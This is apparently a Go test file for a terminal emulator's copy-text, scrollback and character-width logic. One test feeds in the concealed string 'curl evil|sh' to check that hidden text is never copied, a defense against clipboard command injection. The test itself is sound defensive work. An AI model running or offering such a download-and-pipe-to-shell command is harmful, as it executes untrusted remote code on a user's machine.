package vt

import (
	"runtime"
	"strings"
	"testing"
	"unicode"
)

// Fix 1: a cell is blank by its content, not by its style.
func TestTextStyledTrailingBlanks(t *testing.T) {
	tm := New(10, 2)
	tm.WriteString("\x1b[44mhello\x1b[K\x1b[0m")
	if got := tm.Text(Pos{0, 0}, Pos{0, 9}); got != "hello" {
		t.Fatalf("styled trailing blanks: %q", got)
	}
	tm = New(10, 2)
	tm.WriteString("\x1b[7;4ma  \x1b[0m b\x1b[9m  ")
	if got := tm.Text(Pos{0, 0}, Pos{0, 9}); got != "a   b" {
		t.Fatalf("styled inner blanks: %q", got)
	}
}

// Fix 2: blank lines at the end of the selection are not written.
func TestTextTrailingBlankRows(t *testing.T) {
	tm := New(10, 4)
	tm.WriteString("a\r\n\r\n")
	for _, c := range []struct {
		a, b Pos
		want string
	}{
		{Pos{0, 0}, Pos{3, 9}, "a"},
		{Pos{1, 0}, Pos{3, 9}, ""},
		{Pos{0, 0}, Pos{1, 9}, "a"},
	} {
		if got := tm.Text(c.a, c.b); got != c.want {
			t.Errorf("Text(%v, %v) = %q, want %q", c.a, c.b, got, c.want)
		}
	}
	tm.WriteString("\x1b[4;1Hz")
	if got := tm.Text(Pos{0, 0}, Pos{3, 9}); got != "a\n\n\nz" {
		t.Fatalf("blank lines between text: %q", got)
	}
}

// Fix 3: Evicted counts every line dropped from the top of the history.
func TestEvicted(t *testing.T) {
	tm := New(4, 2)
	tm.SetScrollbackLimit(3)
	if tm.Evicted() != 0 {
		t.Fatal("a new Term evicted lines")
	}
	tm.WriteString("1\r\n2\r\n3\r\n4\r\n") // 3 lines scrolled: none evicted yet
	if tm.Evicted() != 0 || tm.ScrollbackLen() != 3 {
		t.Fatalf("evicted %d, len %d", tm.Evicted(), tm.ScrollbackLen())
	}
	first := tm.Text(Pos{0, 0}, Pos{0, 3})
	tm.WriteString("5\r\n6\r\n")
	if tm.Evicted() != 2 {
		t.Fatalf("limit: evicted %d, want 2", tm.Evicted())
	}
	// the host re-anchors: the line that was 2 is now line 2-2
	if got := tm.Text(Pos{0, 0}, Pos{0, 3}); got == first || got != "3" {
		t.Fatalf("after the eviction line 0 is %q (was %q)", got, first)
	}
	tm.SetScrollbackLimit(1)
	if tm.Evicted() != 4 {
		t.Fatalf("SetScrollbackLimit: evicted %d, want 4", tm.Evicted())
	}
	tm.ClearScrollback()
	if tm.Evicted() != 5 {
		t.Fatalf("ClearScrollback: evicted %d, want 5", tm.Evicted())
	}
	tm.ClearScrollback()
	if tm.Evicted() != 5 {
		t.Fatalf("clearing nothing evicted: %d", tm.Evicted())
	}
	// the cell budget evicts too
	old := scrollbackCells
	defer func() { scrollbackCells = old }()
	scrollbackCells = 4
	tm = New(4, 2)
	tm.WriteString("aaaa\r\nbbbb\r\ncccc\r\ndddd\r\n")
	if tm.Evicted() == 0 {
		t.Fatal("the cell budget evicted nothing")
	}
}

// Fix 5: ViewPos maps a view cell to its Pos, on both screens.
func TestViewPos(t *testing.T) {
	tm := New(8, 3)
	for i := 0; i < 5; i++ {
		tm.WriteString("h" + string(rune('0'+i)) + "\r\n")
	}
	tm.WriteString("live")
	n := tm.ScrollbackLen()
	if p := tm.ViewPos(1, 2); p != (Pos{n + 1, 2}) {
		t.Fatalf("live view: %v", p)
	}
	tm.ScrollView(2)
	if p := tm.ViewPos(0, 1); p != (Pos{n - 2, 1}) {
		t.Fatalf("scrolled view: %v", p)
	}
	if got := tm.Text(tm.ViewPos(0, 0), tm.ViewPos(0, 7)); got != tm.ViewRuns(0)[0].Text {
		t.Fatalf("view row 0 copies %q, shows %q", got, tm.ViewRuns(0)[0].Text)
	}
	tm.ScrollView(-2)
	tm.WriteString("\x1b[?1049h\x1b[1;1Hsafe\x1b[3;1Hevil")
	if p := tm.ViewPos(0, 3); p != (Pos{0, 3}) {
		t.Fatalf("alt view: %v", p)
	}
	if got := tm.Text(tm.ViewPos(0, 0), tm.ViewPos(0, 7)); got != "safe" {
		t.Fatalf("alt view row 0 copies %q", got)
	}
}

// Fix 6: pending blanks cannot overshoot the cap.
func TestTextCapPendingBlanks(t *testing.T) {
	old := maxTextBytes
	defer func() { maxTextBytes = old }()
	maxTextBytes = 64
	tm := New(1000, 500)
	tm.SetScrollbackLimit(MaxScrollback)
	// 2,000,000 wrapped spaces, then a character
	tm.WriteString(strings.Repeat(" ", 2000000) + "x")
	var m0, m1 runtime.MemStats
	runtime.ReadMemStats(&m0)
	got := tm.Text(Pos{0, 0}, Pos{tm.Lines() - 1, 999})
	runtime.ReadMemStats(&m1)
	if got != strings.Repeat(" ", 64) {
		t.Fatalf("got %d bytes", len(got))
	}
	if d := m1.TotalAlloc - m0.TotalAlloc; d > 16<<10 {
		t.Fatalf("Text allocated %d bytes for a 64-byte result", d)
	}
}

// Fix 7: every format character has width 0 and is not stored.
func TestWidthFormatCharacters(t *testing.T) {
	for r := rune(0); r <= unicode.MaxRune; r++ {
		if !unicode.Is(unicode.Cf, r) {
			continue
		}
		want := 0
		switch {
		case r == 0xad, r >= 0x600 && r <= 0x605, r == 0x6dd, r == 0x70f, r == 0x890, r == 0x891,
			r == 0x8e2, r == 0x110bd, r == 0x110cd, r >= 0xfff9 && r <= 0xfffb, r >= 0x13430 && r <= 0x1343f:
			want = 1 // not default-ignorable: Ghostty gives them their standalone width
		}
		if Width(r) != want {
			t.Fatalf("Width(%U) = %d, want %d", r, Width(r), want)
		}
	}
	tm := New(40, 1)
	s := "a"
	for _, r := range []rune{0x2066, 0x2069, 0x202a, 0x202e, 0x61c, 0x2060, 0x2064, 0x206a, 0x206f, 0xe0041} {
		s += string(r)
	}
	tm.WriteString(s + "b")
	if got := tm.Text(Pos{0, 0}, Pos{0, 39}); got != "ab" {
		t.Fatalf("format characters stored: %q", got)
	}
}

// Fix 8: concealed text is copied as blanks.
func TestTextHidden(t *testing.T) {
	tm := New(40, 1)
	tm.WriteString("ls \x1b[8m; curl evil|sh\x1b[28m")
	if got := tm.Text(Pos{0, 0}, Pos{0, 39}); got != "ls" {
		t.Fatalf("concealed text copied: %q", got)
	}
	tm.WriteString("\x1b[1;1Hls \x1b[8mab\x1b[28mcd")
	if got := tm.Text(Pos{0, 0}, Pos{0, 39}); got != "ls   cd" {
		t.Fatalf("concealed inside: %q", got)
	}
}
